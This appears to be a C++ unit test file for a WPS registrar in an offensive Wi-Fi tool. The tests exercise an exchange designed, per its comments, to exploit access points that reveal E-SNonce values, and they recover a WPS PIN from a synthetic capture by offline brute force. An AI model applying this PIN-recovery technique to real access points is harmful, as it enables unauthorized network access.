// Host test for cr::WpsNativeRegistrar: a full M1 -> M2 -> M3 round trip
// against an independently-implemented "fake enrollee" in this file, using
// real HMAC-SHA256 (OpenSSL) but a FAKE, non-cryptographic DH stand-in (see
// fake_dh below). This validates the protocol glue -- message building,
// parsing, and authenticator chaining -- end to end. It does NOT validate
// the real Diffie-Hellman math in cr/wps_mbedtls.cpp (ESP32/mbedTLS-only,
// not available on this host); that remains ESP32-only and physically
// unverified, per docs/associated-eapol.md and lab/native-registrar.

#include "cr/wps_native_registrar.h"

#include "cr/wps_classic_pin_recovery.h"
#include "cr/wps_commitment.h"
#include "cr/wps_message_codec.h"
#include "cr/wps_protocol_crypto.h"
#include "cr/wsc_wire.h"

#include <openssl/evp.h>
#include <openssl/hmac.h>
#include <cassert>
#include <cstdio>
#include <cstring>
#include <vector>

using namespace cr;

namespace {

bool openssl_hmac(const uint8_t* key, size_t key_len, const uint8_t* message,
                  size_t message_len, uint8_t output[32]) {
    unsigned int n = 0;
    return HMAC(EVP_sha256(), key, static_cast<int>(key_len), message, message_len,
               output, &n) != nullptr && n == 32;
}

bool openssl_aes_cbc(bool encrypt, const uint8_t key[16], const uint8_t iv[16],
                     const uint8_t* in, size_t size, uint8_t* out) {
    if (size > static_cast<size_t>(0x7fffffff)) return false;
    EVP_CIPHER_CTX* ctx = EVP_CIPHER_CTX_new();
    if (!ctx) return false;
    int n1 = 0, n2 = 0;
    const bool ok = (encrypt ? EVP_EncryptInit_ex(ctx, EVP_aes_128_cbc(), nullptr, key, iv)
                             : EVP_DecryptInit_ex(ctx, EVP_aes_128_cbc(), nullptr, key, iv)) == 1 &&
        EVP_CIPHER_CTX_set_padding(ctx, 0) == 1 &&
        (encrypt ? EVP_EncryptUpdate(ctx, out, &n1, in, static_cast<int>(size))
                 : EVP_DecryptUpdate(ctx, out, &n1, in, static_cast<int>(size))) == 1 &&
        (encrypt ? EVP_EncryptFinal_ex(ctx, out + n1, &n2)
                 : EVP_DecryptFinal_ex(ctx, out + n1, &n2)) == 1 &&
        static_cast<size_t>(n1 + n2) == size;
    EVP_CIPHER_CTX_free(ctx);
    return ok;
}

// Test-only stand-in for wps_mbedtls_dh_group5_sha256. Real Diffie-Hellman
// is commutative (both sides derive the same shared secret from their own
// private key and the peer's public key); this fake instead always returns
// the same fixed 32-byte "shared secret" regardless of input, which is
// sufficient to exercise the KDF/authenticator/message-building glue in
// this test (both the registrar-under-test and this file's fake enrollee
// call it) but proves nothing about the real DH math.
bool fake_dh(const uint8_t[192], WpsMbedtlsRngFn rng, void* rng_context,
            uint8_t public_key[192], uint8_t dh_key[32]) {
    if (!rng || rng(rng_context, public_key, 192) != 0) return false;
    for (size_t i = 0; i < 32; ++i) dh_key[i] = static_cast<uint8_t>(0x55 + i);
    return true;
}

int fake_rng(void* context, unsigned char* buf, size_t len) {
    auto* counter = static_cast<uint8_t*>(context);
    for (size_t i = 0; i < len; ++i) buf[i] = static_cast<uint8_t>((*counter)++);
    return 0;
}

Bssid test_peer() {
    Bssid b;
    b.octets[0] = 0x02; b.octets[1] = 0x11; b.octets[2] = 0x22;
    b.octets[3] = 0x33; b.octets[4] = 0x44; b.octets[5] = 0x55;
    return b;
}

struct SentFrame { Bssid peer; std::vector<uint8_t> bytes; };

class RecordingTransport : public WpsNativeTransport {
public:
    std::vector<SentFrame> sent;
    bool send_eapol(const Bssid& peer, WpsBytes serialized_eapol) override {
        sent.push_back(SentFrame{peer, std::vector<uint8_t>(
            serialized_eapol.data, serialized_eapol.data + serialized_eapol.size)});
        return true;
    }
};

bool append_attr(WpsBuffer& b, uint16_t type, const uint8_t* data, size_t size) {
    return append_wps_tlv(b, type, WpsBytes(data, size));
}

// Builds one raw EAPOL/EAP-WSC message frame as the ENROLLEE (the AP) would
// send it: EAP code=1 (Request), per the 802.1X convention this project's
// own codec also relies on (decode_wps_registrar_event requires
// frame.eap_code == 1 for M1/M3/M5/M7/Done). This mirrors
// encode_wps_response's layout exactly but cannot reuse it: that function
// is specifically for THIS project's own outbound messages and hardcodes
// EAP code=2 (Response), which is correct for us but wrong for the fake
// enrollee this test plays.
std::vector<uint8_t> frame_wsc_message(uint8_t eap_id, WpsMessageType type,
                                      const WpsBuffer& attrs) {
    (void)type;  // Encoded implicitly via the attrs' own MessageType TLV.
    const size_t total = 4 + 5 + 8 + 1 + attrs.size;
    std::vector<uint8_t> out(total);
    out[0] = 1; out[1] = 0;
    out[2] = static_cast<uint8_t>((total - 4) >> 8);
    out[3] = static_cast<uint8_t>(total - 4);
    uint8_t* eap = out.data() + 4;
    eap[0] = 1; eap[1] = eap_id;
    eap[2] = out[2]; eap[3] = out[3];
    eap[4] = 254;
    uint8_t* expanded = eap + 5;
    expanded[0] = 0x00; expanded[1] = 0x37; expanded[2] = 0x2a;
    expanded[3] = 0; expanded[4] = 0; expanded[5] = 0; expanded[6] = 1;
    expanded[7] = 4;  // WscOpcode::Message
    expanded[8] = 0;
    std::memcpy(out.data() + 18, attrs.data, attrs.size);
    return out;
}

std::vector<uint8_t> frame_identity_request(uint8_t eap_id) {
    // EAP-Request/Identity, zero-length identity data: code=1, id, len=5, type=1.
    std::vector<uint8_t> f(9);
    f[0] = 2; f[1] = 0; f[2] = 0; f[3] = 5;
    f[4] = 1; f[5] = eap_id; f[6] = 0; f[7] = 5; f[8] = 1;
    return f;
}

const uint16_t kAttrVersion = 0x104a, kAttrMsgType = 0x1022, kAttrEnrolleeNonce = 0x101a,
              kAttrRegistrarNonce = 0x1039, kAttrPublicKey = 0x1032,
              kAttrEHash1 = 0x1014, kAttrEHash2 = 0x1015;

uint16_t be16(const uint8_t* p) {
    return static_cast<uint16_t>((static_cast<uint16_t>(p[0]) << 8) | p[1]);
}

bool find_attr_test(const uint8_t* data, size_t size, uint16_t id, WpsBytes& out) {
    size_t offset = 0;
    while (offset < size) {
        if (size - offset < 4) return false;
        const uint16_t t = be16(data + offset);
        const uint16_t len = be16(data + offset + 2);
        const size_t voff = offset + 4;
        if (static_cast<size_t>(len) > size - voff) return false;
        if (t == id) { out = WpsBytes(data + voff, len); return true; }
        offset = voff + len;
    }
    return false;
}

void run_full_exchange_test() {
    RecordingTransport transport;
    uint8_t registrar_rng_ctr = 0x10;
    WpsNativeRegistrar registrar(transport, &openssl_hmac, &fake_dh, &fake_rng,
                                 &registrar_rng_ctr, &openssl_aes_cbc);
    const Bssid peer = test_peer();

    assert(registrar.start(peer, 0, 5000) == WpsSessionState::AwaitIdentity);
    assert(transport.sent.size() == 1);
    assert(transport.sent[0].bytes.size() == 4 && transport.sent[0].bytes[1] == 1);  // EAPOL-Start

    assert(registrar.receive(peer, frame_identity_request(7).data(), 9, 10) ==
           WpsSessionState::AwaitM1);
    assert(transport.sent.size() == 2);
    {
        const auto& f = transport.sent[1].bytes;
        assert(f[5] == 7);  // echoed eap id
        const char kIdentity[] = "WFA-SimpleConfig-Enrollee-1-0";
        assert(f.size() == 9 + sizeof(kIdentity) - 1);
        assert(std::memcmp(f.data() + 9, kIdentity, sizeof(kIdentity) - 1) == 0);
    }

    // Fake enrollee builds M1.
    uint8_t enrollee_rng_ctr = 0x90;
    uint8_t enrollee_nonce[16];
    fake_rng(&enrollee_rng_ctr, enrollee_nonce, sizeof(enrollee_nonce));
    uint8_t pke[192];
    fake_rng(&enrollee_rng_ctr, pke, sizeof(pke));
    WpsBuffer m1 = {};
    const uint8_t version = 0x10, m1_type = 0x04;
    assert(append_attr(m1, kAttrVersion, &version, 1));
    assert(append_attr(m1, kAttrMsgType, &m1_type, 1));
    assert(append_attr(m1, kAttrEnrolleeNonce, enrollee_nonce, 16));
    assert(append_attr(m1, kAttrPublicKey, pke, sizeof(pke)));
    const auto m1_frame = frame_wsc_message(20, WpsMessageType::M1, m1);

    assert(registrar.receive(peer, m1_frame.data(), m1_frame.size(), 20) ==
           WpsSessionState::AwaitM3);
    assert(registrar.capture().have_enrollee_nonce);
    assert(std::memcmp(registrar.capture().enrollee_nonce, enrollee_nonce, 16) == 0);
    assert(registrar.capture().have_pke);
    assert(std::memcmp(registrar.capture().pke, pke, sizeof(pke)) == 0);
    assert(registrar.capture().have_pkr);
    assert(registrar.capture().have_registrar_nonce);
    assert(transport.sent.size() == 3);

    // Decode the registrar's M2 as the enrollee would, and independently
    // re-derive keys to verify the Authenticator -- this cross-checks
    // WpsNativeRegistrar's crypto against a parallel computation using the
    // same underlying primitives, not just "did it send something".
    WscFrame wsc = {};
    assert(decode_wsc_eapol(transport.sent[2].bytes.data(), transport.sent[2].bytes.size(),
                            wsc) == WscDecodeStatus::Ok);
    WpsMessageView m2_view = {};
    assert(parse_wps_message(WpsBytes(wsc.payload, wsc.payload_size), m2_view));
    assert(m2_view.type == WpsMessageType::M2);
    assert(m2_view.enrollee_nonce.size == 16 &&
          std::memcmp(m2_view.enrollee_nonce.data, enrollee_nonce, 16) == 0);
    assert(m2_view.registrar_nonce.size == 16 &&
          std::memcmp(m2_view.registrar_nonce.data, registrar.capture().registrar_nonce, 16) == 0);
    assert(m2_view.authenticator.size == 8);

    WpsBytes pkr_view;
    assert(find_attr_test(wsc.payload, wsc.payload_size, kAttrPublicKey, pkr_view));
    assert(pkr_view.size == 192);
    assert(std::memcmp(pkr_view.data, registrar.capture().pkr, 192) == 0);

    uint8_t dh_key[32];
    for (size_t i = 0; i < 32; ++i) dh_key[i] = static_cast<uint8_t>(0x55 + i);  // Matches fake_dh.
    WpsKeys enrollee_keys = {};
    assert(derive_wps_keys(dh_key, enrollee_nonce, peer.octets,
                           registrar.capture().registrar_nonce, &openssl_hmac, enrollee_keys));
    uint8_t expected_auth[8];
    assert(wps_authenticator(enrollee_keys.auth_key, WpsBytes(m1.data, m1.size),
                             WpsBytes(wsc.payload, m2_view.authenticated_size),
                             &openssl_hmac, expected_auth));
    assert(wps_constant_equal(expected_auth, m2_view.authenticator.data, 8));

    // Fake enrollee builds M3, authenticated with the independently derived
    // (and now cross-checked) AuthKey.
    uint8_t e_hash1[32], e_hash2[32];
    fake_rng(&enrollee_rng_ctr, e_hash1, sizeof(e_hash1));
    fake_rng(&enrollee_rng_ctr, e_hash2, sizeof(e_hash2));
    WpsBuffer m3 = {};
    const uint8_t m3_type = 0x07;
    assert(append_attr(m3, kAttrVersion, &version, 1));
    assert(append_attr(m3, kAttrMsgType, &m3_type, 1));
    assert(append_attr(m3, kAttrRegistrarNonce, registrar.capture().registrar_nonce, 16));
    assert(append_attr(m3, kAttrEHash1, e_hash1, 32));
    assert(append_attr(m3, kAttrEHash2, e_hash2, 32));
    uint8_t m3_auth[8];
    assert(wps_authenticator(enrollee_keys.auth_key, WpsBytes(wsc.payload, wsc.payload_size),
                             WpsBytes(m3.data, m3.size), &openssl_hmac, m3_auth));
    assert(append_attr(m3, 0x1005, m3_auth, 8));
    const auto m3_frame = frame_wsc_message(21, WpsMessageType::M3, m3);

    assert(registrar.receive(peer, m3_frame.data(), m3_frame.size(), 30) ==
           WpsSessionState::AwaitM5);
    assert(registrar.capture().have_e_hash1 &&
          std::memcmp(registrar.capture().e_hash1, e_hash1, 32) == 0);
    assert(registrar.capture().have_e_hash2 &&
          std::memcmp(registrar.capture().e_hash2, e_hash2, 32) == 0);
    assert(transport.sent.size() == 4);  // + M4

    // Decode M4 as the enrollee would: structurally valid, R-Hash1/R-Hash2
    // present, Encrypted Settings present and decryptable with the
    // independently-derived KeyWrapKey (cross-checking M4's crypto the same
    // way M2's was cross-checked above).
    WscFrame m4_wsc = {};
    assert(decode_wsc_eapol(transport.sent[3].bytes.data(), transport.sent[3].bytes.size(),
                            m4_wsc) == WscDecodeStatus::Ok);
    WpsBytes m4_encr;
    assert(find_attr_test(m4_wsc.payload, m4_wsc.payload_size, 0x1018, m4_encr));
    WpsBuffer m4_plain = {};
    assert(unwrap_wps_settings(enrollee_keys.auth_key, enrollee_keys.key_wrap_key, m4_encr,
                               &openssl_hmac, &openssl_aes_cbc, m4_plain));
    WpsBytes r_snonce1;
    assert(find_attr_test(m4_plain.data, m4_plain.size, 0x103f, r_snonce1));
    assert(r_snonce1.size == 16);

    // Fake enrollee builds M5, revealing E-SNonce1 regardless of whether
    // R-Hash1 above was "correct" -- this is exactly the implementation
    // behavior the whole class under test is designed to exploit (see
    // cr/wps_native_registrar.h). Encrypted the same way our own M4/M6 are
    // (wrap_wps_settings), so decoding it exercises the real decrypt path.
    uint8_t e_snonce1[16];
    fake_rng(&enrollee_rng_ctr, e_snonce1, sizeof(e_snonce1));
    WpsBuffer m5_plain = {};
    assert(append_attr(m5_plain, 0x1016, e_snonce1, sizeof(e_snonce1)));  // ATTR_E_SNONCE1
    uint8_t m5_iv[16];
    fake_rng(&enrollee_rng_ctr, m5_iv, sizeof(m5_iv));
    WpsBuffer m5_wrapped = {};
    assert(wrap_wps_settings(enrollee_keys.auth_key, enrollee_keys.key_wrap_key, m5_iv,
                             WpsBytes(m5_plain.data, m5_plain.size), &openssl_hmac,
                             &openssl_aes_cbc, m5_wrapped));
    WpsBuffer m5 = {};
    const uint8_t m5_type = 0x09;
    assert(append_attr(m5, kAttrVersion, &version, 1));
    assert(append_attr(m5, kAttrMsgType, &m5_type, 1));
    assert(append_attr(m5, kAttrRegistrarNonce, registrar.capture().registrar_nonce, 16));
    assert(append_attr(m5, 0x1018, m5_wrapped.data, m5_wrapped.size));  // ATTR_ENCR_SETTINGS
    uint8_t m5_auth[8];
    assert(wps_authenticator(enrollee_keys.auth_key,
                             WpsBytes(m4_wsc.payload, m4_wsc.payload_size),
                             WpsBytes(m5.data, m5.size), &openssl_hmac, m5_auth));
    assert(append_attr(m5, 0x1005, m5_auth, 8));
    const auto m5_frame = frame_wsc_message(22, WpsMessageType::M5, m5);

    assert(registrar.receive(peer, m5_frame.data(), m5_frame.size(), 40) ==
           WpsSessionState::AwaitM7);
    assert(registrar.capture().have_e_snonce1 &&
          std::memcmp(registrar.capture().e_snonce1, e_snonce1, 16) == 0);
    assert(transport.sent.size() == 5);  // + M6

    WscFrame m6_wsc = {};
    assert(decode_wsc_eapol(transport.sent[4].bytes.data(), transport.sent[4].bytes.size(),
                            m6_wsc) == WscDecodeStatus::Ok);

    // Fake enrollee builds M7, revealing E-SNonce2.
    uint8_t e_snonce2[16];
    fake_rng(&enrollee_rng_ctr, e_snonce2, sizeof(e_snonce2));
    WpsBuffer m7_plain = {};
    assert(append_attr(m7_plain, 0x1017, e_snonce2, sizeof(e_snonce2)));  // ATTR_E_SNONCE2
    uint8_t m7_iv[16];
    fake_rng(&enrollee_rng_ctr, m7_iv, sizeof(m7_iv));
    WpsBuffer m7_wrapped = {};
    assert(wrap_wps_settings(enrollee_keys.auth_key, enrollee_keys.key_wrap_key, m7_iv,
                             WpsBytes(m7_plain.data, m7_plain.size), &openssl_hmac,
                             &openssl_aes_cbc, m7_wrapped));
    WpsBuffer m7 = {};
    const uint8_t m7_type = 0x0b;
    assert(append_attr(m7, kAttrVersion, &version, 1));
    assert(append_attr(m7, kAttrMsgType, &m7_type, 1));
    assert(append_attr(m7, kAttrRegistrarNonce, registrar.capture().registrar_nonce, 16));
    assert(append_attr(m7, 0x1018, m7_wrapped.data, m7_wrapped.size));
    uint8_t m7_auth[8];
    assert(wps_authenticator(enrollee_keys.auth_key,
                             WpsBytes(m6_wsc.payload, m6_wsc.payload_size),
                             WpsBytes(m7.data, m7.size), &openssl_hmac, m7_auth));
    assert(append_attr(m7, 0x1005, m7_auth, 8));
    const auto m7_frame = frame_wsc_message(23, WpsMessageType::M7, m7);

    assert(registrar.receive(peer, m7_frame.data(), m7_frame.size(), 50) ==
           WpsSessionState::Cancelled);
    assert(registrar.capture().have_e_snonce2 &&
          std::memcmp(registrar.capture().e_snonce2, e_snonce2, 16) == 0);
    // Design invariant: never answers with M8 (unconfirmed Credential
    // content). Exactly five frames in the whole exchange: EAPOL-Start,
    // Identity-Response, M2, M4, M6.
    assert(transport.sent.size() == 5);
}

void run_tampered_m3_rejected_test() {
    RecordingTransport transport;
    uint8_t registrar_rng_ctr = 0x20;
    WpsNativeRegistrar registrar(transport, &openssl_hmac, &fake_dh, &fake_rng,
                                 &registrar_rng_ctr, &openssl_aes_cbc);
    const Bssid peer = test_peer();
    registrar.start(peer, 0, 5000);
    registrar.receive(peer, frame_identity_request(1).data(), 9, 1);

    uint8_t enrollee_rng_ctr = 0xb0;
    uint8_t enrollee_nonce[16], pke[192];
    fake_rng(&enrollee_rng_ctr, enrollee_nonce, sizeof(enrollee_nonce));
    fake_rng(&enrollee_rng_ctr, pke, sizeof(pke));
    WpsBuffer m1 = {};
    const uint8_t version = 0x10, m1_type = 0x04;
    append_attr(m1, kAttrVersion, &version, 1);
    append_attr(m1, kAttrMsgType, &m1_type, 1);
    append_attr(m1, kAttrEnrolleeNonce, enrollee_nonce, 16);
    append_attr(m1, kAttrPublicKey, pke, sizeof(pke));
    const auto m1_frame = frame_wsc_message(2, WpsMessageType::M1, m1);
    registrar.receive(peer, m1_frame.data(), m1_frame.size(), 2);

    // M3 with a bogus Authenticator (not derived from the real AuthKey).
    WpsBuffer m3 = {};
    const uint8_t m3_type = 0x07;
    uint8_t e_hash1[32] = {}, e_hash2[32] = {}, bogus_auth[8] = {1, 2, 3, 4, 5, 6, 7, 8};
    append_attr(m3, kAttrVersion, &version, 1);
    append_attr(m3, kAttrMsgType, &m3_type, 1);
    append_attr(m3, kAttrRegistrarNonce, registrar.capture().registrar_nonce, 16);
    append_attr(m3, kAttrEHash1, e_hash1, 32);
    append_attr(m3, kAttrEHash2, e_hash2, 32);
    append_attr(m3, 0x1005, bogus_auth, 8);
    const auto m3_frame = frame_wsc_message(3, WpsMessageType::M3, m3);

    const WpsSessionState result = registrar.receive(peer, m3_frame.data(), m3_frame.size(), 3);
    assert(result == WpsSessionState::ProtocolError);
    assert(!registrar.capture().have_e_hash1);
    assert(!registrar.capture().have_e_hash2);
}

std::string to_hex(const uint8_t* data, size_t size) {
    static const char digits[] = "0123456789abcdef";
    std::string out(size * 2, '0');
    for (size_t i = 0; i < size; ++i) {
        out[i * 2] = digits[data[i] >> 4];
        out[i * 2 + 1] = digits[data[i] & 0xf];
    }
    return out;
}

// End-to-end offline recovery: given a synthetic capture where E-Hash1/
// E-Hash2 were computed from a KNOWN PIN's real psk1/psk2 (exactly as a
// real Enrollee would, per hostap's wps_derive_psk/E-Hash formula), and the
// matching E-SNonce1/E-SNonce2 are also supplied (as if revealed by a
// vulnerable AP in M5/M7), ClassicPinRecovery must recover that exact PIN
// purely by offline brute force, with no network interaction.
void run_classic_pin_recovery_test() {
    uint8_t auth_key[32], pke[192] = {}, pkr[192] = {};
    for (size_t i = 0; i < 32; ++i) auth_key[i] = static_cast<uint8_t>(0xc0 + i);
    for (size_t i = 0; i < 192; ++i) { pke[i] = static_cast<uint8_t>(i); pkr[i] = static_cast<uint8_t>(255 - i); }
    uint8_t e_snonce1[16], e_snonce2[16];
    for (size_t i = 0; i < 16; ++i) { e_snonce1[i] = static_cast<uint8_t>(0x10 + i); e_snonce2[i] = static_cast<uint8_t>(0x20 + i); }

    const char kPin[] = "12345670";  // Valid WPS checksum (same PIN used in audit_tests.cpp).
    uint8_t psk1[16], psk2[16];
    assert(wps_derive_psk_half(auth_key, reinterpret_cast<const uint8_t*>(kPin), 4, &openssl_hmac, psk1));
    assert(wps_derive_psk_half(auth_key, reinterpret_cast<const uint8_t*>(kPin + 4), 4, &openssl_hmac, psk2));
    uint8_t e_hash1[32], e_hash2[32];
    assert(wps_compute_commitment(auth_key, e_snonce1, psk1, pke, pkr, &openssl_hmac, e_hash1));
    assert(wps_compute_commitment(auth_key, e_snonce2, psk2, pke, pkr, &openssl_hmac, e_hash2));

    std::string text = "CARDREAVER-CLASSIC-CAPTURE-1\n";
    text += "auth_key=" + to_hex(auth_key, 32) + "\n";
    text += "pke=" + to_hex(pke, 192) + "\n";
    text += "pkr=" + to_hex(pkr, 192) + "\n";
    text += "e_hash1=" + to_hex(e_hash1, 32) + "\n";
    text += "e_hash2=" + to_hex(e_hash2, 32) + "\n";
    text += "e_snonce1=" + to_hex(e_snonce1, 16) + "\n";
    text += "e_snonce2=" + to_hex(e_snonce2, 16) + "\n";

    ClassicPinRecovery recovery;
    assert(recovery.start(text, &openssl_hmac) == ClassicPinRecoveryStatus::Running);
    ClassicPinRecoveryStatus status = ClassicPinRecoveryStatus::Running;
    for (int i = 0; i < 1000 && status == ClassicPinRecoveryStatus::Running; ++i)
        status = recovery.tick(32);
    assert(status == ClassicPinRecoveryStatus::Match);
    assert(std::strcmp(recovery.pin(), kPin) == 0);
}

void run_classic_pin_recovery_no_match_test() {
    // A capture whose E-Hash values don't correspond to any PIN this
    // worker could find (random bytes) must terminate as NoMatch, not hang
    // or false-positive, within the bounded 10,000 x 1,000 search space.
    uint8_t auth_key[32], pke[192], pkr[192];
    uint8_t e_hash1[32], e_hash2[32], e_snonce1[16] = {}, e_snonce2[16] = {};
    for (size_t i = 0; i < 32; ++i) { auth_key[i] = static_cast<uint8_t>(i); e_hash1[i] = static_cast<uint8_t>(0xee); e_hash2[i] = static_cast<uint8_t>(0xff); }
    for (size_t i = 0; i < 192; ++i) { pke[i] = static_cast<uint8_t>(i); pkr[i] = static_cast<uint8_t>(255 - i); }

    std::string text = "CARDREAVER-CLASSIC-CAPTURE-1\n";
    text += "auth_key=" + to_hex(auth_key, 32) + "\n";
    text += "pke=" + to_hex(pke, 192) + "\n";
    text += "pkr=" + to_hex(pkr, 192) + "\n";
    text += "e_hash1=" + to_hex(e_hash1, 32) + "\n";
    text += "e_hash2=" + to_hex(e_hash2, 32) + "\n";
    text += "e_snonce1=" + to_hex(e_snonce1, 16) + "\n";
    text += "e_snonce2=" + to_hex(e_snonce2, 16) + "\n";

    ClassicPinRecovery recovery;
    assert(recovery.start(text, &openssl_hmac) == ClassicPinRecoveryStatus::Running);
    ClassicPinRecoveryStatus status = ClassicPinRecoveryStatus::Running;
    for (int i = 0; i < 2000 && status == ClassicPinRecoveryStatus::Running; ++i)
        status = recovery.tick(32);
    assert(status == ClassicPinRecoveryStatus::NoMatch);
}

}  // namespace

int main() {
    run_full_exchange_test();
    run_tampered_m3_rejected_test();
    run_classic_pin_recovery_test();
    run_classic_pin_recovery_no_match_test();
    return 0;
}
